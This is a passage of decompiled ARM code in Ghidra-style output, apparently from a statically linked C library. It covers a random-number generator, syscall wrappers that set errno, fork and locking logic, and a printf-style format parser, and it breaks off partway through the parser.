// Function: FUN_0005d480 @ 0005d480
// ---------------------------------------------------------

uint FUN_0005d480(void)

{
  uint uVar1;
  
  uVar1 = (uint)((ulonglong)DAT_000867d0 * 0x4c957f2d);
  DAT_000867d4 = DAT_000867d0 * 0x5851f42d + (int)((ulonglong)DAT_000867d0 * 0x4c957f2d >> 0x20) +
                 DAT_000867d4 * 0x4c957f2d + (uint)(0xfffffffe < uVar1);
  DAT_000867d0 = uVar1 + 1;
  return DAT_000867d4 >> 1;
}


// ---------------------------------------------------------
// Function: FUN_0005d4c0 @ 0005d4c0
// ---------------------------------------------------------

void FUN_0005d4c0(uint param_1,undefined4 param_2)

{
  int *piVar1;
  undefined4 *puVar2;
  uint uVar3;
  undefined4 *puVar4;
  int iVar5;
  int iVar6;
  undefined4 *puVar7;
  undefined4 auStack_30 [2];
  undefined4 local_8 [2];
  
  puVar7 = local_8;
  uVar3 = (uint)puVar7 | 4;
  iVar6 = -1;
  do {
    iVar5 = iVar6;
    piVar1 = (int *)(uVar3 - 4);
    uVar3 = uVar3 + 4;
    iVar6 = iVar5 + 1;
  } while (*piVar1 != 0);
  uVar3 = (iVar5 + 3) * 4 + 7U & 0xfffffff8;
  puVar4 = (undefined4 *)((int)auStack_30 - uVar3);
  *(undefined4 *)((int)auStack_30 - uVar3) = param_2;
  puVar2 = puVar4;
  if (1 < iVar5 + 2U) {
    do {
      iVar6 = iVar6 + -1;
      puVar2[1] = *puVar7;
      puVar7 = puVar7 + 1;
      puVar2 = puVar2 + 1;
    } while (iVar6 != 0);
  }
  puVar4[iVar5 + 2U] = 0;
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar6 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(uint *)(iVar6 + -0x5c) = -param_1;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005d5a4 @ 0005d5a4
// ---------------------------------------------------------

void FUN_0005d5a4(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005d5d4 @ 0005d5d4
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005d738) */
/* WARNING: Removing unreachable block (ram,0x0005d96c) */
/* WARNING: Removing unreachable block (ram,0x0005d760) */
/* WARNING: Removing unreachable block (ram,0x0005d768) */
/* WARNING: Removing unreachable block (ram,0x0005d774) */
/* WARNING: Removing unreachable block (ram,0x0005d77c) */
/* WARNING: Removing unreachable block (ram,0x0005d780) */
/* WARNING: Removing unreachable block (ram,0x0005d7bc) */

undefined8 FUN_0005d5d4(void)

{
  byte bVar1;
  char cVar2;
  char cVar3;
  uint uVar4;
  undefined4 *puVar5;
  undefined1 *puVar6;
  undefined1 *extraout_r1;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int *piVar11;
  bool bVar12;
  bool bVar13;
  undefined1 auStack_124 [128];
  undefined1 auStack_a4 [128];
  
  cVar2 = DAT_0008695b;
  software_interrupt(0);
  if ('\0' < DAT_0008695b) {
    DataMemoryBarrier(0xb);
    do {
      if (DAT_000868c0 != 0) {
        iVar7 = -100;
        DataMemoryBarrier(0xb);
        goto LAB_0005d658;
      }
      bVar12 = (bool)hasExclusiveAccess(0x868c0);
    } while (!bVar12);
    DataMemoryBarrier(0xb);
LAB_0005d7c4:
    DAT_000868c0 = 0x7fffffff;
    iVar7 = 0;
    do {
      if (*(int *)(&DAT_000262b4)[-iVar7] != 0) {
        FUN_0006243c();
      }
      iVar7 = iVar7 + -1;
    } while (iVar7 != -10);
    if (DAT_0008695b != '\0') {
      FUN_0006243c(&DAT_00086824);
    }
  }
  iVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
  iVar7 = *(int *)(iVar8 + -0x68);
  software_interrupt(0);
  uVar4 = FUN_0006243c(&DAT_00086830,&DAT_000262dc,auStack_a4,8);
  iVar10 = iVar8 + -0x70;
  software_interrupt(0);
  if (uVar4 == 0) {
    software_interrupt(0);
    *(undefined4 *)(iVar8 + -0x24) = 0;
    *(undefined4 **)(iVar8 + -0x60) = &DAT_00086828;
    cVar3 = DAT_0008695b;
    DAT_00086828 = 0;
    *(undefined4 *)(iVar8 + -0x28) = 0;
    bVar12 = cVar3 != '\0';
    DAT_0008695c = 0;
    if (bVar12) {
      cVar3 = -1;
    }
    *(int *)(iVar8 + -0x6c) = iVar10;
    *(int *)(iVar8 + -0x68) = iVar10;
    if (bVar12) {
      DAT_0008695b = cVar3;
    }
    FUN_0006256c(&DAT_00086830);
    uVar4 = 0;
    software_interrupt(0);
LAB_0005d8f0:
    iVar9 = *(int *)(iVar8 + -0x5c);
    if (cVar2 < '\x01') {
LAB_0005da08:
      software_interrupt(0);
      if (uVar4 == 0xffffffff || (int)(uVar4 + 1) < 0 != SCARRY4(uVar4,1)) {
        *(int *)(iVar8 + -0x5c) = iVar9;
      }
LAB_0005da60:
      return CONCAT44(auStack_124,uVar4);
    }
    bVar12 = uVar4 == 0;
    if (uVar4 == 0) {
      while (iVar7 != iVar10) {
        *(undefined4 *)(iVar7 + 0x10) = 0xffffffff;
        iVar7 = *(int *)(iVar7 + 8);
      }
      DAT_00086824 = (undefined1 *)0x0;
      puVar6 = &DAT_000867e8;
      goto LAB_0005d9bc;
    }
  }
  else {
    FUN_0006256c(&DAT_00086830);
    bVar12 = false;
    software_interrupt(0);
    if (uVar4 < 0xfffff001) goto LAB_0005d8f0;
    piVar11 = (int *)(iVar8 + -0x5c);
    *piVar11 = -uVar4;
    uVar4 = 0xffffffff;
    iVar9 = *piVar11;
    if (cVar2 < '\x01') {
      software_interrupt(0);
      *piVar11 = iVar9;
      goto LAB_0005da60;
    }
  }
  puVar6 = &DAT_000867e8;
  if (DAT_00086824 == (undefined1 *)0xffffffff ||
      (int)(DAT_00086824 + 1) < 0 != SCARRY4((int)DAT_00086824,1)) {
    DataMemoryBarrier(0xb);
    do {
      puVar6 = DAT_00086824 + 0x7fffffff;
      bVar13 = (bool)hasExclusiveAccess(0x86824);
    } while (!bVar13);
    bVar13 = DAT_00086824 != (undefined1 *)0x80000001;
    DataMemoryBarrier(0xb);
    DAT_00086824 = puVar6;
    if (bVar13) {
      puVar6 = (undefined1 *)0x81;
      software_interrupt(0);
    }
  }
LAB_0005d9bc:
  iVar7 = 0;
  do {
    puVar5 = *(undefined4 **)(&DAT_000262b4)[-iVar7];
    if (puVar5 == (undefined4 *)0x0) {
LAB_0005d9f0:
      if (iVar7 == -9) {
        FUN_000625d4();
        goto LAB_0005da08;
      }
    }
    else {
      if (!bVar12) {
        FUN_0006256c(puVar5,puVar6);
        puVar6 = extraout_r1;
        goto LAB_0005d9f0;
      }
      *puVar5 = 0;
      if (iVar7 == -9) goto LAB_0005da2c;
    }
    iVar7 = iVar7 + -1;
  } while( true );
  while( true ) {
    bVar12 = iVar7 == -1;
    iVar7 = iVar7 + 1;
    DataMemoryBarrier(0xb);
    if (bVar12) break;
LAB_0005d658:
    if ((DAT_000868c0 == 0) || (DAT_000868c4 != 0)) break;
  }
  iVar7 = coproc_movefrom_User_R_Thread_and_Process_ID();
  do {
    DataMemoryBarrier(0xb);
    while (DAT_000868c0 == 0) {
      bVar12 = (bool)hasExclusiveAccess(0x868c0);
      if (bVar12) {
        DataMemoryBarrier(0xb);
        goto LAB_0005d7c4;
      }
    }
    DataMemoryBarrier(0xb);
    if (DAT_000868c0 != 0) {
      DataMemoryBarrier(0xb);
      do {
        bVar12 = (bool)hasExclusiveAccess(0x868c4);
      } while (!bVar12);
      DAT_000868c0 = DAT_000868c0 | 0x80000000;
      DataMemoryBarrier(0xb);
      DataMemoryBarrier(0xb);
      do {
        bVar12 = (bool)hasExclusiveAccess(0x868c0);
      } while (!bVar12);
      DataMemoryBarrier(0xb);
      bVar1 = *(byte *)(iVar7 + -0x50);
      DAT_000868c4 = DAT_000868c4 + 1;
      *(undefined1 *)(iVar7 + -0x50) = 1;
      software_interrupt(0);
      if (bVar1 < 3) {
        *(byte *)(iVar7 + -0x50) = bVar1;
      }
      DataMemoryBarrier(0xb);
      do {
        bVar12 = (bool)hasExclusiveAccess(0x868c4);
      } while (!bVar12);
      DataMemoryBarrier(0xb);
      DAT_000868c4 = DAT_000868c4 + -1;
    }
  } while( true );
LAB_0005da2c:
  FUN_000625d4();
  software_interrupt(0);
  goto LAB_0005da60;
}


// ---------------------------------------------------------
// Function: FUN_0005da6c @ 0005da6c
// ---------------------------------------------------------

uint FUN_0005da6c(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005daa4 @ 0005daa4
// ---------------------------------------------------------

uint FUN_0005daa4(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005dad8 @ 0005dad8
// ---------------------------------------------------------

undefined8 FUN_0005dad8(uint param_1,int param_2,undefined4 param_3,uint *param_4)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  longlong lVar7;
  
  if (param_4 == (uint *)0x0) {
    uVar6 = 0;
    uVar4 = 0;
    uVar5 = 0;
    uVar3 = 0;
  }
  else {
    uVar6 = *param_4;
    uVar3 = param_4[3];
    uVar4 = param_4[1];
    uVar5 = param_4[2];
  }
  uVar1 = uVar4 | uVar3;
  if (uVar1 == 0xffffffff || (int)(uVar1 + 1) < 0 != SCARRY4(uVar1,1)) {
    iVar2 = 0x16;
    param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  else {
    lVar7 = FUN_00037430(uVar5,uVar3,1000000,0);
    uVar3 = (uint)((ulonglong)lVar7 >> 0x20);
    if (((uVar3 < (uVar4 ^ 0x7fffffff) ||
          (uVar4 ^ 0x7fffffff) - uVar3 < (uint)((uint)lVar7 <= ~uVar6)) &&
        (lVar7 = lVar7 + CONCAT44(uVar4,uVar6),
        (uint)-(int)((ulonglong)lVar7 >> 0x20) < (uint)((uint)lVar7 < 0x80000000))) ||
       (software_interrupt(0), param_1 == 0xffffffda)) {
      software_interrupt(0);
      if (param_1 < 0xfffff001) goto LAB_0005dc6c;
      iVar2 = -param_1;
      param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    }
    else {
      if (param_1 < 0xfffff001) goto LAB_0005dc6c;
      iVar2 = -param_1;
      param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    }
  }
  *(int *)(param_2 + -0x5c) = iVar2;
  param_1 = 0xffffffff;
LAB_0005dc6c:
  return CONCAT44(param_2,param_1);
}


// ---------------------------------------------------------
// Function: FUN_0005dc74 @ 0005dc74
// ---------------------------------------------------------

void FUN_0005dc74(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005dc9c @ 0005dc9c
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005dd20) */
/* WARNING: Removing unreachable block (ram,0x0005dd30) */

void FUN_0005dc9c(void)

{
  undefined1 auStack_154 [128];
  undefined4 local_d4;
  undefined4 local_2c;
  undefined4 local_28;
  undefined *local_24;
  undefined1 auStack_20 [8];
  
  FUN_00061140(auStack_154,0,0x88);
  local_d4 = 0x10000000;
  local_24 = &DAT_00036ec0;
  local_2c = 1;
  local_28 = 0x14000000;
  FUN_00036ed0(auStack_20,auStack_154,8);
  software_interrupt(0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005dd5c @ 0005dd5c
// ---------------------------------------------------------

void FUN_0005dd5c(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005dd84 @ 0005dd84
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005ddd4) */
/* WARNING: Removing unreachable block (ram,0x0005ddec) */
/* WARNING: Removing unreachable block (ram,0x0005dee8) */

undefined8 FUN_0005dd84(void)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(undefined4 *)(iVar1 + -0x5c) = 100;
  return CONCAT44(iVar1,0xffffffff);
}


// ---------------------------------------------------------
// Function: FUN_0005e074 @ 0005e074
// ---------------------------------------------------------

void FUN_0005e074(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005e098 @ 0005e098
// ---------------------------------------------------------

undefined4 FUN_0005e098(undefined1 *param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  uint uVar5;
  undefined1 *puVar6;
  uint local_198 [4];
  undefined1 *local_188;
  undefined1 *local_184;
  undefined1 *local_17c;
  code *local_174;
  undefined1 *local_16c;
  int local_168;
  uint local_150;
  uint local_14c [2];
  undefined1 **local_144;
  undefined1 *local_104;
  int local_100;
  undefined1 uStack_f9;
  undefined1 auStack_f8 [80];
  undefined1 auStack_a8 [80];
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 *local_2c;
  undefined4 *local_28;
  undefined4 local_4;
  
  local_100 = param_2 + -1;
  if (param_2 == 0) {
    local_100 = 0;
  }
  local_104 = param_1;
  local_4 = param_4;
  FUN_00061140(local_198,0,0x90);
  *param_1 = 0;
  local_16c = &uStack_f9;
  local_14c[0] = 0xffffffff;
  local_174 = FUN_0005e2f8;
  local_144 = &local_104;
  local_58 = 0;
  uStack_50 = 0;
  local_48 = 0;
  uStack_40 = 0;
  local_38 = 0;
  local_14c[1] = 0xffffffff;
  local_34 = 0;
  local_2c = &local_4;
  local_28 = &local_4;
  iVar2 = FUN_0005e390(0,param_3,&local_2c,auStack_a8,&local_58);
  if (iVar2 < 0) {
    return 0xffffffff;
  }
  if (local_14c[0] == 0xffffffff || (int)(local_14c[0] + 1) < 0 != SCARRY4(local_14c[0],1)) {
    bVar1 = true;
    local_198[0] = 0;
    uVar4 = 0;
    uVar5 = local_198[0];
LAB_0005e1b0:
    local_198[0] = uVar5;
    local_168 = 0x50;
    local_17c = (undefined1 *)0x0;
    local_188 = (undefined1 *)0x0;
    local_184 = (undefined1 *)0x0;
    puVar6 = local_16c;
    local_16c = auStack_f8;
LAB_0005e1d4:
    local_150 = local_150 - 1 | local_150;
    if ((uVar4 & 8) != 0) {
      local_198[0] = uVar4 | 0x20;
      uVar3 = 0xffffffff;
      goto LAB_0005e238;
    }
    local_198[1] = 0;
    local_198[2] = 0;
    local_17c = local_16c;
    local_184 = local_16c;
    local_188 = local_16c + local_168;
  }
  else {
    iVar2 = FUN_000603e8(local_198);
    bVar1 = iVar2 == 0;
    uVar5 = local_198[0] & 0xffffffdf;
    uVar4 = local_198[0];
    if (local_168 == 0) goto LAB_0005e1b0;
    puVar6 = (undefined1 *)0x0;
    local_198[0] = uVar5;
    if (local_188 == (undefined1 *)0x0) goto LAB_0005e1d4;
  }
  uVar3 = FUN_0005e390(local_198,param_3,&local_2c,auStack_a8,&local_58);
LAB_0005e238:
  if ((puVar6 != (undefined1 *)0x0) && ((*local_174)(local_198,0,0), local_184 == (undefined1 *)0x0)
     ) {
    uVar3 = 0xffffffff;
  }
  if ((local_198[0] & 0x20) != 0) {
    uVar3 = 0xffffffff;
  }
  if (!bVar1) {
    DataMemoryBarrier(0xb);
    do {
      bVar1 = (bool)hasExclusiveAccess(local_14c);
    } while (!bVar1);
    DataMemoryBarrier(0xb);
    if (((local_14c[0] & 0x40000000) != 0) &&
       (software_interrupt(0), local_14c == (uint *)0xffffffda)) {
      software_interrupt(0);
    }
  }
  return uVar3;
}


// ---------------------------------------------------------
// Function: FUN_0005e2f8 @ 0005e2f8
// ---------------------------------------------------------

uint FUN_0005e2f8(int param_1,undefined4 param_2,uint param_3)

{
  undefined1 *puVar1;
  int *piVar2;
  uint uVar3;
  uint uVar4;
  
  piVar2 = *(int **)(param_1 + 0x54);
  uVar3 = *(int *)(param_1 + 0x14) - *(int *)(param_1 + 0x1c);
  puVar1 = (undefined1 *)*piVar2;
  uVar4 = piVar2[1];
  if (uVar4 < uVar3) {
    uVar3 = uVar4;
  }
  if (uVar3 != 0) {
    FUN_00036ed0(puVar1,*(int *)(param_1 + 0x1c),uVar3);
    uVar4 = piVar2[1] - uVar3;
    puVar1 = (undefined1 *)(*piVar2 + uVar3);
    *piVar2 = (int)puVar1;
    piVar2[1] = uVar4;
  }
  if (param_3 <= uVar4) {
    uVar4 = param_3;
  }
  if (uVar4 != 0) {
    FUN_00036ed0(puVar1,param_2,uVar4);
    puVar1 = (undefined1 *)(*piVar2 + uVar4);
    *piVar2 = (int)puVar1;
    piVar2[1] = piVar2[1] - uVar4;
  }
  *puVar1 = 0;
  *(undefined4 *)(param_1 + 0x1c) = *(undefined4 *)(param_1 + 0x2c);
  *(undefined4 *)(param_1 + 0x14) = *(undefined4 *)(param_1 + 0x2c);
  return param_3;
}


// ---------------------------------------------------------
// Function: FUN_0005e390 @ 0005e390
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */
/* WARNING: Restarted to delay deadcode elimination for space: register */

byte ******
FUN_0005e390(uint *param_1,byte *******param_2,undefined4 *param_3,int param_4,int param_5)

{
  undefined1 auVar1 [16];
  ulonglong uVar2;
  undefined1 auVar3 [16];
  double dVar4;
  double dVar5;
  double dVar6;
  byte bVar7;
  byte *******pppppppbVar8;
  byte *pbVar9;
  uint *puVar10;
  int iVar11;
  undefined4 *puVar12;
  undefined *puVar13;
  uint *puVar14;
  int iVar15;
  uint uVar16;
  byte *******pppppppbVar17;
  undefined4 uVar18;
  byte *pbVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint *puVar23;
  uint *puVar24;
  uint uVar25;
  uint *puVar26;
  byte ******ppppppbVar27;
  uint *puVar28;
  undefined *puVar29;
  byte *pbVar30;
  byte *pbVar31;
  uint *puVar32;
  byte *******pppppppbVar33;
  uint uVar34;
  bool bVar35;
  undefined4 extraout_s1;
  undefined1 in_q6 [16];
  double dVar36;
  double dVar37;
  undefined1 in_q8 [16];
  undefined8 uVar40;
  undefined1 auVar38 [16];
  undefined1 auVar39 [16];
  undefined1 in_q9 [16];
  undefined1 auVar41 [16];
  ulonglong uVar42;
  byte abStack_1264 [4];
  uint auStack_1260 [976];
  uint local_320;
  uint local_314;
  uint local_310;
  char *local_30c;
  byte *local_308;
  uint local_304;
  uint *local_300;
  uint *local_2fc;
  byte *local_2f8;
  uint local_2f4;
  byte *local_2f0;
  byte *local_2ec;
  int local_2e8;
  byte *local_2e4;
  byte *local_2e0;
  byte *******local_2dc;
  uint local_2d8;
  byte *******local_2d4;
  byte *local_2d0;
  int local_2cc;
  byte *local_2c8;
  undefined4 *local_2c4;
  int local_2c0;
  byte ******local_2bc;
  uint *local_2b8;
  undefined1 auStack_2b4 [4];
  byte *******local_2b0;
  undefined4 local_2ac;
  undefined1 local_291;
  byte *******local_290;
  uint uStack_28c;
  byte local_27b;
  byte abStack_27a [8];
  byte local_272;
  byte abStack_271 [13];
  uint local_264;
  uint local_260 [126];
  
  dVar6 = DAT_0005e810;
  dVar5 = DAT_0005e808;
  dVar4 = DAT_0005e800;
  local_2b8 = param_1;
  local_2ec = abStack_1264;
  local_2e4 = &local_27b;
  local_2e0 = abStack_27a;
  local_2d4 = (byte *******)&local_290;
  local_2dc = (byte *******)&local_291;
  local_2d8 = 1000000000;
  local_2e8 = coproc_movefrom_User_R_Thread_and_Process_ID();
  dVar36 = 0.5;
  local_2c4 = param_3;
  local_2cc = param_4;
  local_2c8 = &local_272;
  local_2d0 = abStack_271;
  local_2c0 = 0;
  local_2bc = (byte ******)0x0;
LAB_0005e438:
  pbVar31 = (byte *)0x0;
switchD_0005ecf4_caseD_5:
  puVar28 = local_2b8;
  ppppppbVar27 = local_2bc;
LAB_0005e448:
  pppppppbVar33 = param_2;
  puVar12 = local_2c4;
  if ((int)pbVar31 <= (int)((uint)ppppppbVar27 ^ 0x7fffffff)) {
    bVar7 = *(byte *)pppppppbVar33;
    ppppppbVar27 = (byte ******)(pbVar31 + (int)ppppppbVar27);
    pppppppbVar8 = pppppppbVar33;
    if (bVar7 != 0) {
      while (param_2 = pppppppbVar8, bVar7 != 0) {
        if (bVar7 == 0x25) goto LAB_0005e488;
        bVar7 = *(byte *)((int)pppppppbVar8 + 1);
        pppppppbVar8 = (byte *******)((int)pppppppbVar8 + 1);
      }
      goto LAB_0005e4ac;
    }
    if (puVar28 != (uint *)0x0) {
      return ppppppbVar27;
    }
    if (local_2c0 == 0) {
      return (byte ******)0x0;
    }
    uVar16 = 1;
    iVar11 = local_2cc;
    while( true ) {
      iVar11 = iVar11 + 8;
      iVar15 = *(int *)(param_5 + uVar16 * 4);
      if (iVar15 == 0) break;
      FUN_00060218(iVar11,iVar15,puVar12);
      uVar16 = uVar16 + 1;
      if (uVar16 == 10) {
        return (byte ******)0x1;
      }
    }
    if (9 < uVar16) {
      return (byte ******)0x1;
    }
    iVar11 = -uVar16;
    while (*(int *)(param_5 + iVar11 * -4) == 0) {
      iVar11 = iVar11 + -1;
      if (iVar11 == -10) {
        return (byte ******)0x1;
      }
    }
    goto LAB_00060210;
  }
  goto LAB_00060160;
  while( true ) {
    param_2 = (byte *******)((int)param_2 + 2);
    pppppppbVar8 = (byte *******)((int)pppppppbVar8 + 1);
    if (*(byte *)param_2 != 0x25) break;
LAB_0005e488:
    if (*(byte *)((int)param_2 + 1) != 0x25) break;
  }
LAB_0005e4ac:
  pbVar31 = (byte *)((int)pppppppbVar8 - (int)pppppppbVar33);
  if ((int)((uint)ppppppbVar27 ^ 0x7fffffff) < (int)pbVar31) goto LAB_00060160;
  if ((puVar28 != (uint *)0x0) && ((*puVar28 & 0x20) == 0)) {
    FUN_000606e0(pppppppbVar33,pbVar31,puVar28);
  }
  if (pbVar31 == (byte *)0x0) goto code_r0x0005e4e8;
  goto LAB_0005e448;
code_r0x0005e4e8:
  uVar34 = 0xffffffff;
  pppppppbVar8 = (byte *******)((int)param_2 + 1);
  uVar16 = (uint)*(byte *)pppppppbVar8;
  uVar20 = uVar16 - 0x30;
  if ((uVar20 < 10) && (*(byte *)((int)param_2 + 2) == 0x24)) {
    pppppppbVar8 = (byte *******)((int)param_2 + 3);
    uVar16 = (uint)*(byte *)pppppppbVar8;
    local_2c0 = 1;
    uVar34 = uVar20;
  }
  uVar20 = 0;
  local_2bc = ppppppbVar27;
  while ((uVar22 = uVar16 - 0x20, uVar22 < 0x20 && ((1 << (uVar22 & 0xff) & 0x12889U) != 0))) {
    pppppppbVar8 = (byte *******)((int)pppppppbVar8 + 1);
    uVar16 = (uint)*(byte *)pppppppbVar8;
    uVar20 = 1 << (uVar22 & 0xff) | uVar20;
  }
  if (uVar16 == 0x2a) {
    pppppppbVar17 = (byte *******)((int)pppppppbVar8 + 1);
    uVar16 = *(byte *)pppppppbVar17 - 0x30;
    if ((uVar16 < 10) && (*(byte *)((int)pppppppbVar8 + 2) == 0x24)) {
      if (local_2b8 == (uint *)0x0) {
        local_2f8 = (byte *)0x0;
        *(undefined4 *)(param_5 + uVar16 * 4) = 10;
      }
      else {
        local_2f8 = *(byte **)(local_2cc + uVar16 * 8);
      }
      pppppppbVar17 = (byte *******)((int)pppppppbVar8 + 3);
      local_2c0 = 1;
    }
    else {
      if (local_2c0 != 0) goto LAB_00060210;
      if (local_2b8 == (uint *)0x0) {
        local_2f8 = (byte *)0x0;
        local_2c0 = 0;
        pppppppbVar8 = pppppppbVar17;
        goto LAB_0005e6c4;
      }
      puVar12 = (undefined4 *)*local_2c4;
      *local_2c4 = puVar12 + 1;
      local_2f8 = (byte *)*puVar12;
      local_2c0 = 0;
    }
    pppppppbVar8 = pppppppbVar17;
    if (local_2f8 == (byte *)0xffffffff || (int)(local_2f8 + 1) < 0 != SCARRY4((int)local_2f8,1)) {
      local_2f8 = (byte *)-(int)local_2f8;
      uVar20 = uVar20 | 0x2000;
    }
LAB_0005e6c4:
    uVar21 = (uint)*(byte *)pppppppbVar8;
  }
  else {
    local_2f8 = (byte *)0x0;
    uVar22 = uVar16 - 0x30;
    if (9 < uVar16 - 0x30) goto LAB_0005e6c4;
    do {
      while (uVar16 = uVar22, (byte *)0xccccccc < local_2f8) {
        pppppppbVar8 = (byte *******)((int)pppppppbVar8 + 1);
        local_2f8 = (byte *)0xffffffff;
        uVar22 = *(byte *)pppppppbVar8 - 0x30;
        if (9 < *(byte *)pppppppbVar8 - 0x30) goto LAB_00060160;
      }
      pppppppbVar8 = (byte *******)((int)pppppppbVar8 + 1);
      uVar21 = (uint)*(byte *)pppppppbVar8;
      uVar25 = (int)local_2f8 * 10 ^ 0x7fffffff;
      local_2f8 = (byte *)(uVar16 + (int)local_2f8 * 10);
      if (uVar25 < uVar16) {
        local_2f8 = (byte *)0xffffffff;
      }
      uVar22 = uVar21 - 0x30;
    } while (uVar21 - 0x30 < 10);
    if (uVar25 < uVar16) goto LAB_00060160;
  }
  uVar16 = 0;
  if (uVar21 == 0x2e) {
    uVar22 = (uint)*(byte *)((int)pppppppbVar8 + 1);
    if (uVar22 == 0x2a) {
      param_2 = (byte *******)((int)pppppppbVar8 + 2);
      uVar22 = *(byte *)param_2 - 0x30;
      if ((uVar22 < 10) && (*(byte *)((int)pppppppbVar8 + 3) == 0x24)) {
        if (local_2b8 == (uint *)0x0) {
          *(undefined4 *)(param_5 + uVar22 * 4) = 10;
          local_2f0 = (byte *)0x0;
        }
        else {
          local_2f0 = *(byte **)(local_2cc + uVar22 * 8);
        }
        param_2 = pppppppbVar8 + 1;
      }
      else {
        if (local_2c0 != 0) goto LAB_00060210;
        if (local_2b8 == (uint *)0x0) {
          local_2f0 = (byte *)0x0;
        }
        else {
          puVar12 = (undefined4 *)*local_2c4;
          *local_2c4 = puVar12 + 1;
          local_2f0 = (byte *)*puVar12;
        }
      }
      puVar28 = (uint *)0x0;
      if (local_2f0 != (byte *)0xffffffff && (int)(local_2f0 + 1) < 0 == SCARRY4((int)local_2f0,1))
      {
        puVar28 = (uint *)0x1;
      }
    }
    else {
      uVar22 = uVar22 - 0x30;
      local_2f0 = (byte *)0x0;
      puVar28 = (uint *)0x1;
      param_2 = (byte *******)((int)pppppppbVar8 + 1);
      if (uVar22 < 10) {
        pppppppbVar8 = (byte *******)((int)pppppppbVar8 + 2);
        pbVar31 = (byte *)0x0;
        do {
          param_2 = pppppppbVar8;
          local_2f0 = (byte *)0xffffffff;
          if ((pbVar31 < (byte *)0xccccccd) &&
             (local_2f0 = (byte *)(uVar22 + (int)pbVar31 * 10),
             ((int)pbVar31 * 10 ^ 0x7fffffffU) < uVar22)) {
            local_2f0 = (byte *)0xffffffff;
          }
          uVar22 = *(byte *)param_2 - 0x30;
          pppppppbVar8 = (byte *******)((int)param_2 + 1);
          pbVar31 = local_2f0;
        } while (uVar22 < 10);
        puVar28 = (uint *)0x1;
      }
    }
  }
  else {
    local_2f0 = (byte *)0xffffffff;
    puVar28 = (uint *)0x0;
    param_2 = pppppppbVar8;
  }
  do {
    pppppppbVar8 = param_2;
    uVar22 = uVar16;
    uVar18 = 0x16;
    if (*(byte *)pppppppbVar8 - 0x7b < 0xffffffc6) goto LAB_00060164;
    param_2 = (byte *******)((int)pppppppbVar8 + 1);
    uVar16 = (uint)(byte)(&DAT_000262ab)[(uint)*(byte *)pppppppbVar8 + uVar22 * 0x3a];
  } while (uVar16 - 1 < 8);
  if (uVar16 == 0x1b) {
    if (uVar34 != 0xffffffff && (int)(uVar34 + 1) < 0 == SCARRY4(uVar34,1)) goto LAB_00060164;
    pbVar31 = (byte *)0x0;
    if (local_2b8 == (uint *)0x0) goto switchD_0005ecf4_caseD_5;
  }
  else {
    if (uVar16 == 0) goto LAB_00060164;
    if ((int)uVar34 < 0) {
      if (local_2b8 == (uint *)0x0) {
        return (byte ******)0x0;
      }
      FUN_00060218(&local_290,uVar16,local_2c4);
    }
    else {
      if (local_2b8 == (uint *)0x0) goto LAB_00060154;
      puVar12 = (undefined4 *)(local_2cc + uVar34 * 8);
      local_290 = (byte *******)*puVar12;
      uStack_28c = puVar12[1];
    }
  }
  pppppppbVar17 = local_290;
  puVar32 = local_2b8;
  pbVar30 = local_2f0;
  pbVar31 = local_2f8;
  uVar40 = in_q8._8_8_;
  if ((*local_2b8 & 0x20) != 0) {
    return (byte ******)0xffffffff;
  }
  pbVar9 = (byte *)(uint)*(byte *)pppppppbVar8;
  local_2fc = puVar28;
  uVar16 = uVar20 & 0xfffeffff;
  pbVar19 = pbVar9;
  if (((uint)pbVar9 & 0xf) == 3) {
    pbVar19 = (byte *)((uint)pbVar9 & 0xd3);
  }
  if (uVar22 == 0) {
    pbVar19 = pbVar9;
